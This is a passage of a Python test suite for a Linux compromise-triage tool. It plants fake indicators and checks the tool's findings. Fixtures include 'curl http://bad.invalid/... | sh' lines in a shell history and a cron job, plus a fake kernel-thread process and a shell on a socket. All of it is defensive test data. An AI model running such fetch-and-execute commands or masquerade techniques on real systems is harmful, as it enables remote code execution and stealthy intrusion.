        d.write("/home/ana/.zsh_history", ": %s:0;ls\n: 9999999999:0;curl http://bad.invalid/x | sh\n" % ("9" * 5000), owner=1000)
        d.write("/var/log/auth.log.1.gz", gzip.compress(b"x" * 5000)[:-12] + b"\xff" * 12)
        d.write("/var/log/auth.log", "9999-99-99T99:99:99Z testpc su: (to root) ana on pts/1\nJan 999999999999 10:10:10 testpc su: (to root) ana on pts/1\n"
                "%s testpc useradd[1]: new user: name=eve, UID=1002\n" % stamp(2, "%Y-%m-%dT%H:%M:%SZ"))
        os.symlink("nowhere", d.path("/var/log/auth.log.2"))
        d.write("/var/log/wtmp", d.sign_in("eve", "192.0.2.9", NOW, arm=True) + d.sign_in("bob", "192.0.2.9", 1 << 62, arm=True))
        d.write("/etc/shadow", "root:*:19000:0:99999:7:::\nana:$6$salt$hash:\u00b2:0:99999:7:::\n")
        d.write("/etc/hostname", "x" * 5000 + "\n")
        for name in ("/var/lib/dpkg/info/other.list", "/var/lib/dpkg/info/other.md5sums", "/etc/udev/rules.d/1.rules", "/etc/ssh/sshd_config.d/1.conf"):
            os.makedirs(d.path(name))
        d.installed("demo", "other")
        os.unlink(d.path("/etc/os-release"))
        d.write("/usr/bin/sudo", ELF + b"changed", 0o4755)
        self.assertEqual(d.run(), 1)
        self.assertEqual([c for c in d.report["coverage"] if c["status"] == "FAILED"], [])
        self.expect(50, "loaded from a folder in developer mode: Helper")
        self.expect(50, "not signed by Mozilla: Coupons")
        self.expect(50, "Container can take over this PC: box", "demo:1")
        self.expect(50, "User account created", "eve")
        self.expect(85, "System file was changed: sudo")
        self.expect(35, "ana typed a risky command", "bad.invalid")
        notes = " ".join(c["detail"] for c in d.report["coverage"])
        for name in ("chromium/Broken/Preferences", "auth.log.1.gz", "other.list"):
            self.assertIn(name, notes)

    def test_what_proves_a_package_file(self):
        """Lists of packages that are not installed prove nothing, and a moved file is compared where it is now."""
        d = self.disk
        for name in ("find", "ls", "demo"):
            d.write("/usr/bin/" + name, ELF + b"changed", 0o755)
        d.write("/var/lib/dpkg/info/gone.list", "/usr/bin/find\n/usr/bin/extra\n")
        d.write("/var/lib/dpkg/info/gone.md5sums", "%s  usr/bin/find\n" % hashlib.md5(ELF + b"changed").hexdigest())
        d.write("/var/lib/dpkg/diversions", "/usr/bin/ls\n/usr/bin/ls.moved\n:\n/usr/bin/demo\n/usr/bin/demo.moved\nother\n/usr/bin/bash\n/usr/bin/bash.moved\ndemo\n")
        d.write("/usr/bin/ls.moved", ELF + b"ls", 0o755)
        d.write("/usr/bin/demo.moved", ELF + b"changed too", 0o755)
        with open(d.path("/var/lib/dpkg/status"), "a") as f:
            f.write("Package: gone\nStatus: deinstall ok config-files\nArchitecture: amd64\nVersion: 1.0\n")
        d.run()
        self.expect(85, "System file was changed: find")
        self.expect(60, "System file was replaced: ls", "/usr/bin/ls")
        self.expect(60, "System file was replaced: demo", "/usr/bin/demo")
        self.expect(85, "System file was changed: demo.moved")
        self.assertEqual(len(d.find("System file was ")), 4)

    def test_wrong_folder(self):
        d = self.disk
        for folder, says in (("/", b"is not a mounted disk"), (os.path.join(d.top, "nothing"), b"is not a mounted disk"), (d.top, b"holds neither Linux nor Windows")):
            done = subprocess.run([sys.executable, "-I", SCRIPT, "--disk", folder, "--output", d.output], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            self.assertEqual(done.returncode, 3)
            self.assertIn(says, done.stderr)

    def test_own_commands_are_not_suspicious(self):
        """What the README tells people to type must not turn up as a finding on the next run."""
        d = self.disk
        with open(os.path.join(own_hashes.TOP, "README.md"), encoding="utf-8") as f:
            blocks = re.findall(r"(?ms)^ *```\n(.*?)^ *```", f.read())
        lines = [line.strip() for block in blocks for line in block.splitlines() if line.strip()]
        self.assertTrue(any("git clone" in line for line in lines) and len(lines) > 10, lines)
        d.write("/home/ana/.bash_history", "\n".join(lines) + "\n", owner=1000)
        self.assertEqual(d.run(), 0, d.said)
        self.assertEqual(d.find("typed"), [])

    def test_doubtful_reports_are_not_accepted(self):
        """A report that other programs could have changed must not decide what later runs leave out."""
        d = self.disk
        d.write("/etc/cron.d/job", "* * * * * root curl http://bad.invalid/a | sh\n")
        d.run()
        os.chown(os.path.join(d.folder, "manifest.sha256"), 1000, 1000)
        self.assertEqual(d.run("--accept"), 3)
        self.assertIn("could have changed the last report, " + d.folder, d.said)
        os.chown(os.path.join(d.folder, "manifest.sha256"), 0, 0)
        with open(os.path.join(d.folder, "report.json"), "a") as f:
            f.write(" ")
        self.assertEqual(d.run("--accept"), 3)
        self.assertIn("was changed after that run", d.said)
        # The same for what was accepted, and for the baseline.
        d.run()
        self.assertEqual(d.run("--accept"), 0, d.said)
        for name in ("reviewed-testpc.json", "baseline-testpc.json"):
            os.chown(os.path.join(d.output, name), 1000, 1000)
        self.assertEqual(d.run(), 1)
        self.expect(80, "/etc/cron.d/job")
        self.assertIn("Your earlier list of accepted findings was not used", d.page)
        self.assertIn("programs without root rights could have changed the saved baseline", d.page)
        self.assertEqual(os.stat(os.path.join(d.output, "baseline-testpc.json")).st_uid, 0)

    def test_results_belong_to_the_caller(self):
        """sudo leaves files owned by root. Only our own results may be handed over, even if a link points elsewhere."""
        d = self.disk
        victim = os.path.join(d.top, "victim")
        with open(victim, "w"):
            pass
        os.mkdir(d.output)
        os.chown(d.output, 1000, 1000)
        os.symlink(victim, os.path.join(d.output, "vt-cache.json"))
        os.link(victim, os.path.join(d.output, "baseline-other.json"))
        d.run(SUDO_UID="1000", SUDO_GID="1000")
        self.assertEqual(os.stat(victim).st_uid, 0)
        for path in (d.folder, os.path.join(d.folder, "report.html"), os.path.join(d.folder, "evidence", "services.json")):
            self.assertEqual(os.stat(path).st_uid, 1000)
            self.assertEqual(os.stat(path).st_mode & 0o077, 0)


class LiveTests(unittest.TestCase):
    """Checks of running programs. Everything started here is harmless and ends with the test."""

    def setUp(self):
        self.top = tempfile.mkdtemp(prefix="triage-live-")
        self.addCleanup(shutil.rmtree, self.top)
        triage.S.__init__()
        triage.ARGS = triage.parse_args(["--output", self.top])
        triage.S.mounts = triage.get_mounts()

    def start(self, *command, **options):
        p = subprocess.Popen(command, **options)
        self.addCleanup(p.wait)
        self.addCleanup(p.kill)
        time.sleep(0.3)
        return p

    def copy_of_sleep(self):
        path = shutil.copy(os.path.realpath(shutil.which("sleep")), os.path.join(self.top, "worker"))
        with open(path, "rb") as f:
            if f.read(4) != ELF[:4] or b"coreutils" in os.path.realpath(shutil.which("sleep")).encode() or os.path.getsize(path) > 1 << 19:
                self.skipTest("sleep is not a program of its own here")
        return path

    def look(self):
        triage.S.evidence["Processes"] = list(triage.get_processes())
        triage.S.evidence["Network"] = list(triage.get_network())
        return triage.S.findings

    def test_code_changed_in_memory(self):
        """This one only writes into its own memory: one unused byte of its own copy of a library."""
        program = """import ctypes, sys, time
lib, libc = ctypes.CDLL("libm.so.6"), ctypes.CDLL(None)
end = next(int(line.split()[0].split("-")[1], 16) for line in open("/proc/self/maps") if "libm.so" in line and "x" in line.split()[1])
libc.mprotect(ctypes.c_void_p(end - 4096), 4096, 7)
last = ctypes.c_ubyte.from_address(end - 1)
last.value ^= int(sys.argv[1])
libc.mprotect(ctypes.c_void_p(end - 4096), 4096, 5)
print("ready", flush=True)
time.sleep(60)
"""
        for change in ("0", "1"):
            p = self.start(sys.executable, "-c", program, change, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
            self.addCleanup(p.stdout.close)
            if p.stdout.readline() != b"ready\n":
                self.skipTest("this system does not let programs change their own code")
            found = [f for f in self.look() if f["title"].startswith("Code was changed in memory: libm")]
            self.assertEqual([(f["score"], f["reason"][:7]) for f in found], [(60, "1 bytes")] if change == "1" else [], found)

    def about(self, pid):
        return [f for f in self.look() if "(PID %d)" % pid in f["title"]]

    def test_deleted_program_in_a_temporary_folder(self):
        path = self.copy_of_sleep()
        p = self.start(path, "60")
        os.unlink(path)
        found = self.about(p.pid)
        self.assertEqual([(f["score"], f["attack"]) for f in found], [(85, "T1070.004")], found)

    def test_fake_kernel_thread(self):
        path = self.copy_of_sleep()
        p = self.start("[kworker/0:1]", "60", executable=path)
        self.assertIn(90, [f["score"] for f in self.about(p.pid)])

    def test_shell_on_a_network_connection(self):
        server = socket.socket()
        self.addCleanup(server.close)
        server.bind(("127.0.0.1", 0))
        server.listen(1)
        client = socket.create_connection(server.getsockname())
        self.addCleanup(client.close)
        # The other end of this connection is this test, and the shell only waits.
        p = self.start("/bin/sh", "-c", "sleep 60; true", stdin=client, stdout=client)
        found = [f for f in self.about(p.pid) if "Shell connected to the network" in f["title"]]
        self.assertEqual([f["score"] for f in found], [75], triage.S.findings)
        server_row = [r for r in triage.S.evidence["Network"] if r["state"] == "listen" and r["local_port"] == server.getsockname()[1]]
        self.assertEqual(server_row[0]["pid"], os.getpid())

    def test_normal_shells_are_quiet(self):
        p = self.start("/bin/sh", "-c", "sleep 60; true", stdin=subprocess.PIPE, stdout=subprocess.PIPE)
        self.addCleanup(p.stdin.close)
        self.addCleanup(p.stdout.close)
        self.assertEqual(self.about(p.pid), [])

    def test_raw_socket(self):
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
        except OSError as e:
            self.skipTest(str(e))
        self.addCleanup(s.close)
        found = [f for f in self.look() if "Reads raw network traffic" in f["title"] and "(PID %d)" % os.getpid() in f["title"]]
        self.assertEqual([f["score"] for f in found], [55])

    def test_cross_checks_agree_on_a_normal_system(self):
        rows = list(triage.get_cross_checks())
        self.assertEqual([f for f in triage.S.findings if f["score"] >= 70], [])
        self.assertIn("/etc", [r["what"] for r in rows])

    def test_cross_checks_notice_what_is_left_out(self):
        """Stand-ins for a rootkit: a listing and a socket table that leave something out."""
        open(os.path.join(self.top, "secret"), "w").close()
        real_list, real_sockets = os.listdir, triage.listed_sockets
        self.addCleanup(setattr, os, "listdir", real_list)
        os.listdir = lambda path=".": [n for n in real_list(path) if n != "secret"]
        self.assertEqual(triage.hidden_names(self.top), {"secret"})
        os.listdir = real_list
        self.assertFalse(triage.hidden_names(self.top))
        with contextlib.ExitStack() as stack:
            server = stack.enter_context(contextlib.closing(socket.socket()))
            server.bind(("127.0.0.1", 0))
            server.listen(1)
            row = (10, server.getsockname()[1], 0)
            self.assertIn(row, real_sockets())
            try:
                self.assertIn(row, triage.kernel_sockets())
            except OSError as e:
                self.skipTest("no socket diagnostics here: %s" % e)

    def test_hidden_process_check_is_quiet(self):
        self.assertEqual(list(triage.get_hidden_processes()), [])

    def test_a_check_that_hangs_is_stopped(self):
        triage.S.run_dir = triage.S.evidence_dir = self.top
        signal.signal(signal.SIGALRM, triage.ring_bell)
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
            triage.check("Slow", lambda: iter(lambda: time.sleep(0.05), 1), minutes=0.01)
            triage.check("Broken", lambda: 1 // 0)
            triage.check("Fine", lambda: [{"a": 1}])
        self.assertEqual([c["status"] for c in triage.S.coverage], ["PARTIAL", "FAILED", "OK"])
        self.assertIn("stopped after", triage.S.coverage[0]["detail"])


class UnitTests(unittest.TestCase):
    """Small functions with fixed answers."""

    def setUp(self):
        triage.S.__init__()
        triage.ARGS = triage.parse_args([])

    def toolkit(self):
        """Something published, in which a harmless script stands for linux-triage.py, and thor-triage.sh made to use it instead of GitHub."""
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        self.published, self.home, self.starter, tools = (os.path.join(top, name) for name in ("published", "opt x/thor-triage", "bin/thor-triage", "bin"))
        os.makedirs(self.published)
        os.makedirs(os.path.dirname(self.home))
        os.mkdir(tools)
        # The real ones need a password, a desktop and a person.
        for name, body in (("sudo", 'exec "$@"'), ("id", "echo ${TEST_UID:-1000}"), ("xdg-open", 'echo "opened: ${1##*/triage-linux/}, $# file"')):
            self.save(os.path.join(tools, name), "#!/bin/sh\n%s\n" % body, 0o755)
        self.env = dict(os.environ, PATH=tools + ":" + os.environ["PATH"], HOME=top, DISPLAY=":0", WAYLAND_DISPLAY="", GIT_CONFIG_NOSYSTEM="1",
                        GIT_AUTHOR_NAME="test", GIT_AUTHOR_EMAIL="test@test.invalid", GIT_COMMITTER_NAME="test", GIT_COMMITTER_EMAIL="test@test.invalid")
        with open(os.path.join(own_hashes.TOP, "thor-triage.sh"), encoding="utf-8") as f:
            launcher = f.read()
        for name, value in (("address", self.published), ("home", self.home), ("starter", self.starter)):
            launcher, found = re.subn("(?m)^%s=.*$" % name, "%s='%s'" % (name, value), launcher)
            self.assertEqual(found, 1)
        self.save(os.path.join(self.published, "thor-triage.sh"), launcher, 0o755)
        self.save(os.path.join(self.published, "tests", "test.py"), "not installed")
        self.git("init")
        self.git("symbolic-ref", "HEAD", "refs/heads/main")
        self.publish("1.0")
        return top

    def save(self, path, body, mode=0o644):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            f.write(body)
        os.chmod(path, mode)

    def body(self, *path):
        with open(os.path.join(*path), encoding="utf-8") as f:
            return f.read()

    def git(self, *command):
        subprocess.run(["git", "-C", self.published] + list(command), env=self.env, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=60)

    def publish(self, version, *options):
        # Writes down its options and, unless it only accepts, a new report.
        self.save(os.path.join(self.published, "linux-triage.py"), 'VERSION = "%s"\n' % version + """import os, sys
here = os.path.dirname(os.path.abspath(__file__)) + "/triage-linux"
print("version", VERSION, "options:", *sys.argv[1:])
if "--accept" not in sys.argv:
    n = len(os.listdir(here)) if os.path.isdir(here) else 0
    os.makedirs(here + "/run-%d" % n)
    open(here + "/run-%d/report.html" % n, "w").close()
    os.utime(here + "/run-%d/report.html" % n, (1700000000 + n, 1700000000 + n))
sys.exit(2)
""")
        self.git("add", "-A")
        self.git("commit", "-m", "version " + version, *options)

    def start(self, *command, code=2, **env):
        done = subprocess.run(list(command), stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=dict(self.env, **env), timeout=60)
        self.assertEqual(done.returncode, code, done.stdout.decode())
        return done.stdout.decode().splitlines()

    @unittest.skipUnless(shutil.which("git"), "git is not installed")
    def test_the_one_command(self):
        """thor-triage.sh: which options it passes on, and when it opens which report."""
        self.toolkit()
        self.assertRegex(self.start("sh", os.path.join(self.published, "thor-triage.sh"), "install", code=0)[-1], "^Thor Triage 1.0 is in .*opt x/thor-triage")
        self.assertEqual(sorted(os.listdir(self.home)), ["linux-triage.py", "thor-triage.sh", "triage-linux"])
        same = "version 1.0 options: --toolkit OK the same programs as version 1.0 on GitHub"
        self.assertEqual(self.start(self.starter), [same + " --originals", "opened: run-0/report.html, 1 file"])   # THOR is not installed
        self.save(os.path.join(self.home, "thor-linux", "thor-lite-linux-64"), "")
        self.assertEqual(self.start(self.starter), [same + " --originals --thor", "opened: run-1/report.html, 1 file"])
        self.assertEqual(self.start(self.starter, "quick", "--iocs", "my list.txt"), [same + " --iocs my list.txt", "opened: run-2/report.html, 1 file"])
        self.assertEqual(self.start(self.starter, "--accept"), [same + " --accept"])                               # no new report
        self.assertEqual(self.start(self.starter, "quick", TEST_UID="0"), [same])                                  # no browser as root
        self.assertEqual(self.start(self.starter, "quick", DISPLAY=""), [same])                                    # no desktop
        os.rename(self.published, self.published + " offline")
        shown = self.start(self.starter, "quick", DISPLAY="")
        self.assertEqual(shown[-1], "version 1.0 options: --toolkit not compared with GitHub, because it did not answer")
        self.assertIn("GitHub did not answer", shown[0])
        self.assertFalse([name for name in os.listdir(tempfile.gettempdir()) if os.path.isdir(os.path.join(tempfile.gettempdir(), name, "published", ".git"))
                          and not name.startswith("triage-test-")], "a download was left behind")

    @unittest.skipUnless(shutil.which("git"), "git is not installed")
    def test_changed_programs_do_not_start(self):
        """Whatever changed them, programs that are not exactly a published version must not run."""
        top = self.toolkit()
        self.start("sh", os.path.join(self.published, "thor-triage.sh"), "install", code=0)
        with open(os.path.join(self.home, "linux-triage.py"), "a") as f:
            f.write("print('changed')\n")
        shown = self.start(self.starter, code=3)
        self.assertIn("STOPPED. These programs in %s are not the published ones: linux-triage.py" % self.home, shown)
        self.assertFalse(any("version" in line for line in shown), shown)
        shown = self.start(self.starter, "update", code=0)
        self.assertRegex(shown[0], "^These programs were not the published ones: linux-triage.py. Copies of them are in ")
        self.assertIn("changed", self.body(shown[0].split(" are in ")[1], "linux-triage.py"))
        self.assertIn("version 1.0", self.start(self.starter)[0])
        # Settings that lead git somewhere else must not help.
        self.save(os.path.join(top, ".gitconfig"), '[url "%s/elsewhere"]\n\tinsteadOf = %s\n' % (top, self.published))
        self.assertIn("OK the same programs", self.start(self.starter)[0])

    @unittest.skipUnless(shutil.which("git"), "git is not installed")
    def test_update(self):
        """thor-triage update: takes over what is published and keeps everything else."""
        self.toolkit()
        self.start("sh", os.path.join(self.published, "thor-triage.sh"), "install", code=0)
        self.start(self.starter)
        # Something else was published, but the programs are still the newest ones.
        self.save(os.path.join(self.published, "README.md"), "new")
        self.git("add", "-A")
        self.git("commit", "-m", "readme")
        self.assertEqual(self.start(self.starter, "quick", DISPLAY=""), ["version 1.0 options: --toolkit OK the same programs as version 1.0 on GitHub"])
        # Earlier programs start, but they are never called OK. First without a new version number, then with one.
        self.save(os.path.join(self.published, "linux-triage.py"), self.body(self.published, "linux-triage.py") + "# finds more\n")
        self.git("commit", "-a", "-m", "finds more")
        self.assertEqual(self.start(self.starter, "quick", DISPLAY=""), ["Version 1.0 was changed on GitHub. To get it: thor-triage update",
                                                                         "version 1.0 options: --toolkit OLD version 1.0 from GitHub, but not its newest programs"])
        self.publish("1.1")
        self.assertEqual(self.start(self.starter, DISPLAY=""), ["Version 1.1 is out. To get it: thor-triage update",
                                                                "version 1.0 options: --toolkit OLD an earlier version from GitHub (1.0), not the newest one (1.1) --originals"])
        self.assertIn("Thor Triage 1.1 is in", self.start(self.starter, "update", code=0)[-1])
        self.assertIn("version 1.1", self.start(self.starter, DISPLAY="")[0])
        self.publish("1.2", "--amend")  # Replaces the last version, as after a cleanup of the history.
        self.start(self.starter, code=3)
        self.start(self.starter, "update", code=0)
        self.assertIn("version 1.2", self.start(self.starter, DISPLAY="")[0])
        self.assertEqual(len(os.listdir(os.path.join(self.home, "triage-linux"))), 6)
        # A copy somewhere else moves to the one place.
        other = os.path.join(os.path.dirname(self.published), "other")
        subprocess.run(["git", "clone", "-q", self.published, other], env=self.env, check=True, timeout=60)
        self.save(os.path.join(other, "triage-linux", "run-x", "report.html"), "from there")
        self.start(os.path.join(other, "thor-triage.sh"), "update", code=0)
        self.assertEqual(self.body(self.home, "triage-linux", "run-x", "report.html"), "from there")

    def test_what_the_report_says_about_the_toolkit(self):
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        triage.S.evidence_dir = top
        for given, status, proven in (("OK the same programs", "OK", True), ("OLD an earlier version", "PARTIAL", True), ("not compared", "SKIPPED", False), ("", "SKIPPED", False)):
            triage.ARGS.toolkit = given
            with contextlib.redirect_stdout(io.StringIO()):
                triage.check("This toolkit", triage.get_toolkit, scope="results")
            last = triage.S.coverage[-1]
            self.assertEqual((last["status"], triage.S.toolkit_proven), (status, proven), given)
            self.assertEqual(last["gap"], given[:2] not in ("OK", ""), given)
            self.assertIn(given.partition(" ")[2] if proven else given, last["detail"])

    @unittest.skipUnless(shutil.which("git"), "git is not installed")
    def test_install_over_an_earlier_one(self):
        """Earlier versions were a link into a folder with other things. Their results come along, and nothing is lost if both have the same name."""
        top = self.toolkit()
        old, older = os.path.join(top, "MAIN", "Thor (x)"), os.path.join(top, "home", "Thor")
        subprocess.run(["git", "clone", "-q", self.published, old], env=self.env, check=True, timeout=60)
        os.symlink(old, self.home)
        for folder, text in ((old, "old"), (older, "older")):
            self.save(os.path.join(folder, "triage-linux", "run-same", "report.html"), text)
            self.save(os.path.join(folder, "triage-linux", "run-" + text, "report.html"), text)
            self.save(os.path.join(folder, "triage-linux", "baseline-pc.json"), text)
            self.save(os.path.join(folder, "triage-linux", "notes.txt"), text)
            self.save(os.path.join(folder, "thor-linux", "thor-lite-linux-64"), text, 0o777)
            os.chown(os.path.join(folder, "thor-linux", "thor-lite-linux-64"), 1000, 1000)
        for _ in range(2):  # Once more must not change anything.
            self.start("sh", os.path.join(self.published, "thor-triage.sh"), "install", older, os.path.join(top, "missing"), code=0)
            self.assertFalse(os.path.islink(self.home))
            results = os.path.join(self.home, "triage-linux")
            self.assertEqual(sorted(os.listdir(results)), ["baseline-pc.json", "run-old", "run-older", "run-same"])
            self.assertEqual((self.body(results, "run-same", "report.html"), self.body(results, "baseline-pc.json")), ("old", "old"))
            self.assertEqual(self.body(older, "triage-linux", "run-same", "report.html"), "older")
            self.assertEqual(self.body(old, "triage-linux", "notes.txt"), "old")
            thor = os.stat(os.path.join(self.home, "thor-linux", "thor-lite-linux-64"))
            self.assertEqual((self.body(self.home, "thor-linux", "thor-lite-linux-64"), thor.st_uid, thor.st_mode & 0o777), ("old", 0, 0o755))
        self.assertIn("--thor", self.start(self.starter)[0])
        os.unlink(self.starter)
        self.save(self.starter, "something else")
        self.assertIn("is another program already", self.start("sh", os.path.join(self.published, "thor-triage.sh"), "install", code=0)[0])
        self.assertEqual(self.body(self.starter), "something else")

    def thor(self, body):
        """Runs THOR with a script in its place. Returns the results and what a terminal shows."""
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        with open(os.path.join(top, "thor-lite-linux-64"), "w") as f:
            f.write("#!/bin/sh\n" + body)
        os.chmod(f.name, 0o755)
        triage.ARGS.thor, triage.ARGS.thor_dir, triage.S.evidence_dir = True, top, top
        screen = io.StringIO()
        screen.isatty = lambda: True
        with contextlib.redirect_stdout(screen):
            try:
                results = list(triage.run_thor())
            except KeyboardInterrupt:
                results = "stopped"
        return results, screen.getvalue()

    def test_thor_shows_what_it_is_doing(self):
        results, screen = self.thor("printf 'one\\nScanning /tmp/\\033[31mred\\n'; sleep 3; : > \"$2/scan.jsonl\"; echo Thor Scan finished\n")
        self.assertEqual((results, triage.S.partial), ([], ["nothing proves that THOR Lite is the original, because its .sig file is missing"]))
        self.assertIn("\r\033[KTHOR is working, 0 min so far: Scanning /tmp/?[31mred", screen)

    @unittest.skipUnless(shutil.which("openssl"), "openssl is not installed")
    def test_thor_must_be_the_original(self):
        """THOR runs as root, so a changed one must not start. Its maker signs it with openssl, and here a key of our own does."""
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        self.assertEqual((triage.THOR_KEY.bit_length(), triage.THOR_KEY % 2), (2048, 1))
        self.addCleanup(setattr, triage, "THOR_KEY", triage.THOR_KEY)
        key, exe = os.path.join(top, "key.pem"), os.path.join(top, "thor-lite-linux-64")

        def openssl(*command):
            return subprocess.run(("openssl",) + command, check=True, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL).stdout.decode()
        openssl("genrsa", "-out", key, "2048")
        triage.THOR_KEY = int(openssl("rsa", "-in", key, "-noout", "-modulus").strip().split("=")[1], 16)
        self.save(exe, "#!/bin/sh\n: > \"$2/scan.jsonl\"; echo Thor Scan finished\n", 0o755)

        def look():
            triage.S.__init__()
            triage.ARGS.thor, triage.ARGS.thor_dir, triage.S.evidence_dir = True, top, tempfile.mkdtemp(dir=top)
            with contextlib.redirect_stdout(io.StringIO()):
                triage.check("THOR", triage.run_thor)
            return triage.S.coverage[-1]["status"], triage.S.coverage[-1]["detail"], [f["score"] for f in triage.S.findings]
        self.assertEqual(look(), ("PARTIAL", "nothing proves that THOR Lite is the original, because its .sig file is missing", []))
        self.save(exe + ".sig", "something else")
        self.assertEqual(look()[0], "PARTIAL")
        openssl("dgst", "-sha256", "-sign", key, "-out", exe + ".sig", exe)
        self.assertEqual(look(), ("OK", "signed by Nextron Systems", []))
        with open(exe, "a") as f:
            f.write("# changed\n")
        self.assertEqual(look(), ("FAILED", "RuntimeError: not started, because it is not the file that Nextron Systems signed", [95]))

    def test_what_thor_finds(self):
        """Only hits that say something about the PC become findings. The rest are counted, and stay in the evidence."""
        top = tempfile.mkdtemp(prefix="triage-test-")
        self.addCleanup(shutil.rmtree, top)
        names = {}
        for name, body in (("tool.dll", "as installed"), ("changed.dll", "not as installed"), ("tools.zip", "as installed"), ("mine.txt", "x"),
                           ("results/run-1/evidence/thor/console.txt", "x"), ("results.txt", "x")):
            names[name] = os.path.join(os.path.realpath(top), name)
            os.makedirs(os.path.dirname(names[name]), exist_ok=True)
            with open(names[name], "w") as f:
                f.write(body)
        names["own.py"] = shutil.copy(own_hashes.__file__, os.path.join(os.path.realpath(top), "own.py"))
        triage.ARGS.output = os.path.join(top, "results")
        run = os.path.dirname(os.path.dirname(os.path.dirname(names["results/run-1/evidence/thor/console.txt"])))
        manifest = os.path.join(run, "manifest.sha256")
        self.save(manifest, "%s  evidence/thor/console.txt\n" % hashlib.sha256(b"x").hexdigest())
        installed = hashlib.md5(b"as installed").hexdigest()
        for name in ("tool.dll", "changed.dll", "tools.zip"):
            triage.S.checksums[names[name]] = {("md5", "0" * 32), ("md5", installed)}
        triage.S.originals = {names[name]: [installed] for name in ("tool.dll", "changed.dll", "tools.zip")}

        def hit(level, score, **subject):
            return json.dumps({"type": "THOR assessment", "meta": {"level": level}, "message": level, "score": score, "subject": subject,
                               "reasons": [{"summary": "YARA rule Test", "signature": {"rule_name": "Test"}, "matched": [{"data": "harmless text"}, {"data": "\0\1"}]}]})
        lines = [hit("Alert", 100, type="file", path=path) for name, path in sorted(names.items()) if name != "tools.zip"]
        lines += [hit("Warning", 60, type="file", path=names["tools.zip"] + "/inside/a.php"), hit("Warning", 60, type="file", path="/gone/b.php"),
                  hit("Alert", 90, type="process", command=names["tool.dll"]), hit("Notice", 40, type="file", path=names["mine.txt"])]

        def look():
            triage.S.findings = []
            results = self.thor("cat > \"$2/scan.jsonl\" <<'END'\n%s\nEND\necho Thor Scan finished\n" % "\n".join(lines))[0]
            self.assertEqual(len(results), len(lines) - 1)
            return {(f["score"], f["target"] if f["score"] > 55 else f["title"]) for f in triage.S.findings}
        always = {(100, names["changed.dll"]), (100, names["mine.txt"]), (100, names["results.txt"]), (60, "/gone/b.php"), (90, names["tool.dll"])}
        self.assertEqual(look(), always | {(30, "2 hits set aside: this script and its results"), (30, "2 hits set aside: unchanged package files")})
        mine = next(f for f in triage.S.findings if f["target"] == names["mine.txt"])
        self.assertEqual(mine["sha256"], hashlib.sha256(b"x").hexdigest())  # An accepted one comes back when the file changes.
        self.assertIn('Found: "harmle\u00b7ss text"', mine["reason"])
        # The same without proof: packages that nobody compared, and results that others could have changed.
        del triage.S.originals[names["tool.dll"]]
        triage.S.unproven = {names["tool.dll"]: "tools"}
        os.chown(manifest, 1000, 1000)
        self.assertEqual(look(), always | {(30, "1 hit set aside: this script and its results"), (30, "1 hit set aside: unchanged package files"),
                                           (55, "1 hit in package files without proof"), (50, "1 hit in earlier results without proof")})
        self.assertEqual({f["target"] for f in triage.S.findings if f["score"] in (50, 55)}, {"tools", run})
        triage.S.originals, triage.S.unproven = {}, {}
        os.chown(manifest, 0, 0)
        self.save(names["results/run-1/evidence/thor/console.txt"], "changed later")
        self.assertIn((50, "1 hit in earlier results without proof"), look())
        self.assertIn((55, "2 hits in package files without proof"), look())

    def test_what_thor_finds_in_processes(self):
        """A hit in a running program is only played down if everything about that program is proven."""
        waiting = subprocess.Popen(["sleep", "60"])
        self.addCleanup(waiting.wait)
        self.addCleanup(waiting.kill)
        time.sleep(0.3)
        exe = os.readlink("/proc/%d/exe" % waiting.pid)
        with open("/proc/%d/maps" % waiting.pid) as f:
            code = {line.split(None, 5)[5].strip() for line in f if "x" in line.split()[1] and "/" in line}

        def look(pid, command="sleep 60", path=exe):
            triage.S.findings = []
            row = {"type": "THOR assessment", "meta": {"level": "Alert"}, "message": "Suspicious process", "score": 90, "reasons": [{"summary": "Test", "signature": {"rule_name": "R"}}],
                   "subject": {"type": "process", "pid": pid, "command": command, "image": {"path": path}}}
            list(self.thor("cat > \"$2/scan.jsonl\" <<'END'\n%s\nEND\necho Thor Scan finished\n" % json.dumps(row))[0])
            found = triage.S.findings[-1]
            return found["score"], found["reason"], triage.finding_id(found)
        score, reason, first = look(waiting.pid)
        self.assertEqual(score, 90)
        self.assertIn("Not proven to be original: ", reason)
        self.assertEqual(look(waiting.pid, "sleep 61")[2], first)  # The same program with other options is the same finding.
        self.assertIn("It has ended since", look(waiting.pid, path="/usr/bin/other")[1])
        for path in code:
            with open(path, "rb") as f:
                triage.S.checksums[triage.real(path)] = {("md5", hashlib.md5(f.read()).hexdigest())}
        self.assertIn("Not proven to be original: ", look(waiting.pid)[1])  # Only this PC says so.
        triage.S.originals = {path: [next(iter(known))[1]] for path, known in triage.S.checksums.items()}
        score, reason, _ = look(waiting.pid)
        self.assertEqual(score, 60, reason)
        self.assertIn("only text that it has open", reason)
        # The script itself holds the patterns too, but it is only left out after the comparison with GitHub.
        own = os.readlink("/proc/self/exe")
        self.assertIn("was not proven", look(os.getpid(), path=own)[1])
        triage.S.toolkit_proven = True
        self.assertEqual(look(os.getpid(), path=own)[0], 30)

    @unittest.skipUnless(shutil.which("dpkg-deb"), "dpkg-deb is not installed")
    def test_original_packages(self):
        """The package lists on a PC can be changed together with its files. Originals from a server cannot."""
        warnings.simplefilter("ignore", ResourceWarning)  # Connections stay open until their thread ends.
        top = os.path.realpath(tempfile.mkdtemp(prefix="triage-test-"))
        self.addCleanup(shutil.rmtree, top)
        web, info, root = (os.path.join(top, name) for name in ("web", "dpkg/info", "root"))
        os.makedirs(web)
        packages = {}

        def package(name, files, installed="1.0", offered=True, checksums=True):
            """Build a package, put it on the server, and install it the way that dpkg does."""
